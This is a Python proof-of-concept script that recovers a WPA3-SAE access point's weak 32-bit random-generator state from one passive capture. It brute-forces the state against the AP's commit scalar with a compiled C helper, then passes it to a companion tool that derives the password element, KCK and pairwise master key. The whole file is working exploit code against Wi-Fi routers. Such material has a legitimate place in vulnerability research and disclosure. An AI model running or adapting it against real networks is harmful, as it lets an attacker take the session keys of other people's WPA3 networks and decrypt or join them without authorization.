#!/usr/bin/env python3
"""Offline state search: recover the AP's RandomByte register from one passive WPA3-SAE capture.

Nothing is transmitted. Group 19 only. The AP's commit scalar is a 256-bit check value for the 32-bit
generator state:

    scalar = (rand + mask) mod r,     rand || mask = the first 64 RandomByte() bytes from the state

The search needs only the AP's commit. The PMK check also needs the client's commit and one confirm frame:
the found state is handed to sae_pmk_from_capture.py, which derives the password element, KCK and PMK and
recomputes the confirm value.

usage:  python3 -I sae_state_search.py --pcap login.pcap [--bssid aa:bb:cc:dd:ee:ff] [--threads N]
                                       [--commit-index N] [--limit N] [--all] [--no-verify]
"""
import argparse
import os
import struct
import subprocess
import sys
import time

_here = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _here)
from mtkpoc import p256 as E, sae as V

BIN = os.path.join(_here, 'sae_state_search')
SRC = os.path.join(_here, 'sae_state_search.c')


def build():
    """Build the C search helper when it is missing or older than its source."""
    if os.path.exists(BIN) and os.path.getmtime(BIN) >= os.path.getmtime(SRC):
        return
    print('building the state-search helper (sae_state_search.c) ...')
    try:
        r = subprocess.run(['make', '-C', _here, 'sae_state_search'],
                           capture_output=True, text=True)
    except OSError:
        r = None
    if r is not None and r.returncode == 0 and os.path.exists(BIN):
        return
    cc = os.environ.get('CC', 'cc')
    r = subprocess.run([cc, '-O3', '-std=c11', '-pthread', '-o', BIN, SRC], capture_output=True, text=True)
    if r.returncode != 0:
        sys.exit('could not build %s:\n%s' % (BIN, (r.stdout + r.stderr).strip()))


def pick_bssid(path, bssid):
    """The BSSID to use: the one given, or the only BSSID with AP commits in the capture."""
    if bssid is not None:
        return bssid
    found = {f['bssid'] for f in V.ap_commits(path)}
    if len(found) == 1:
        return found.pop()
    if not found:
        sys.exit('no AP SAE commit (Authentication, algorithm 3, sequence 1) found in %s' % path)
    sys.exit('AP commits from several BSSIDs in %s (%s); select one with --bssid' % (
        path, ', '.join(sorted(b.hex(':') for b in found))))


def unique_ap_commits(path, bssid):
    """Distinct AP commits in air order (retransmissions of the same commit collapsed)."""
    out, seen = [], set()
    for f in V.ap_commits(path, bssid):
        key = f['body'][:98]
        if key not in seen:
            seen.add(key)
            out.append(f)
    if not out:
        sys.exit('no AP SAE commit from %s in %s' % (bssid.hex(':'), path))
    return out


def exchange_counts(path, bssid):
    """(AP commits, client commits, confirm frames) in the capture, for a clear verification error."""
    ap_commit = sta_commit = confirms = 0
    for link, p in V.pcap_frames(path):
        if link == 127:
            if len(p) < 4:
                continue
            p = p[struct.unpack('<H', p[2:4])[0]:]
        elif link != 105:
            continue
        if len(p) < 30 or p[0] != 0xb0 or (p[1] & 0x40):
            continue
        alg, seq, _status = struct.unpack('<HHH', p[24:30])
        if alg != 3:
            continue
        if seq == 1:
            if p[10:16] == bssid:
                ap_commit += 1
            else:
                sta_commit += 1
        elif seq == 2:
            confirms += 1
    return ap_commit, sta_commit, confirms


def search(scalar, threads, limit, keep_going):
    """Run the C helper; return (list of states, exit status). Its progress is shown on stderr."""
    cmd = [BIN, '--scalar', '%064x' % scalar, '--threads', str(threads), '--limit', str(limit)]
    if keep_going:
        cmd.append('--all')
    p = subprocess.Popen(cmd, stdout=subprocess.PIPE, text=True)
    out, _ = p.communicate()
    states = [int(line.split()[1], 16) for line in out.splitlines() if line.startswith('FOUND ')]
    return states, p.returncode


def show_state(state, scalar):
    stream = V.stream_from(state, 64)[0]
    rand = int.from_bytes(stream[:32], 'big')
    mask = int.from_bytes(stream[32:64], 'big')
    print('   state %#010x' % state)
    print('   rand    %064x' % rand)
    print('   mask    %064x' % mask)
    print('   (rand + mask) mod r equals the captured scalar:', (rand + mask) % E.R == scalar)
    return rand, mask


def verify_with_existing_tool(state, path, bssid):
    """Hand the state to sae_pmk_from_capture.py, exactly as for a register read from the router."""
    print('\nhanding state %#010x to sae_pmk_from_capture.py\n' % state)
    r = subprocess.run([sys.executable, os.path.join(_here, 'sae_pmk_from_capture.py'),
                        hex(state), path, bssid.hex(':')], capture_output=True, text=True)
    sys.stdout.write(r.stdout)
    sys.stderr.write(r.stderr)
    return 'RESULT: MATCH' in r.stdout


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--pcap', help='capture with one complete WPA3-SAE login (radiotap or raw 802.11; pcap or pcapng)')
    ap.add_argument('--bssid', type=V.mac, help='AP BSSID (default: detect when the capture has only one)')
    ap.add_argument('--commit-index', type=int,
                    help='which distinct AP commit to use, 0-based (default: the last one)')
    ap.add_argument('--threads', type=int, default=os.cpu_count() or 1, help='search threads (default: all CPUs)')
    ap.add_argument('--limit', type=lambda x: int(x, 0), default=1 << 32,
                    help='exclusive upper bound of the candidate search (default 2^32 = every nonzero state)')
    ap.add_argument('--all', action='store_true', help='keep searching after the first match')
    ap.add_argument('--no-verify', action='store_true', help='stop after the state search; do not derive the PMK')
    a = ap.parse_args()
    if not a.pcap:
        ap.error('need --pcap')
    if a.threads < 1 or a.limit < 1:
        ap.error('--threads and --limit must be positive')
    build()
    bssid = pick_bssid(a.pcap, a.bssid)
    commits = unique_ap_commits(a.pcap, bssid)
    idx = len(commits) - 1 if a.commit_index is None else a.commit_index
    if not 0 <= idx < len(commits):
        ap.error('--commit-index out of range (the capture has %d distinct AP commits)' % len(commits))
    f = commits[idx]
    scalar, _element = V.parse_commit_body(f['body'])
    print('capture %s' % a.pcap)
    print('AP %s -> client %s, packet %d, status %d%s' % (
        f['bssid'].hex(':'), f['sta'].hex(':'), f['pkt'], f['status'],
        ' (hash-to-element)' if f['status'] == 126 else ''))
    if len(commits) > 1:
        print('%d distinct AP commits in the capture; using index %d (the %s one)' % (
            len(commits), idx, 'last' if idx == len(commits) - 1 else 'selected'))
    print('AP commit scalar %064x' % scalar)
    print('searching %s candidate states on %d thread(s) ...' % (
        ('2^32' if a.limit == 1 << 32 else str(a.limit)), a.threads))
    t0 = time.time()
    states, _rc = search(scalar, a.threads, a.limit, a.all)
    elapsed = time.time() - t0
    if not states:
        print('RESULT: no register state matches this scalar in the searched range (%.1f s).' % elapsed)
        print('Check that this is a group-19 AP commit and that rand/mask were drawn back to back.')
        sys.exit(2)
    print('RESULT: %d matching state(s) in %.1f s' % (len(states), elapsed))
    ap_n, sta_n, conf_n = exchange_counts(a.pcap, bssid)
    verified = False
    for state in states:
        show_state(state, scalar)
        if a.no_verify:
            continue
        if not (ap_n and sta_n and conf_n):
            print('   PMK check skipped: the capture has %d AP commit, %d client commit and %d confirm frame(s);'
                  ' a complete login is needed.' % (ap_n, sta_n, conf_n))
            continue
        verified |= verify_with_existing_tool(state, a.pcap, bssid)
    if a.no_verify or verified:
        sys.exit(0)
    if not (ap_n and sta_n and conf_n):
        print('the state was found; only the PMK check could not be run from this capture')
        sys.exit(0)
    sys.exit('the state matches the scalar but the derived PMK did not reproduce a confirm value')


if __name__ == '__main__':
    main()
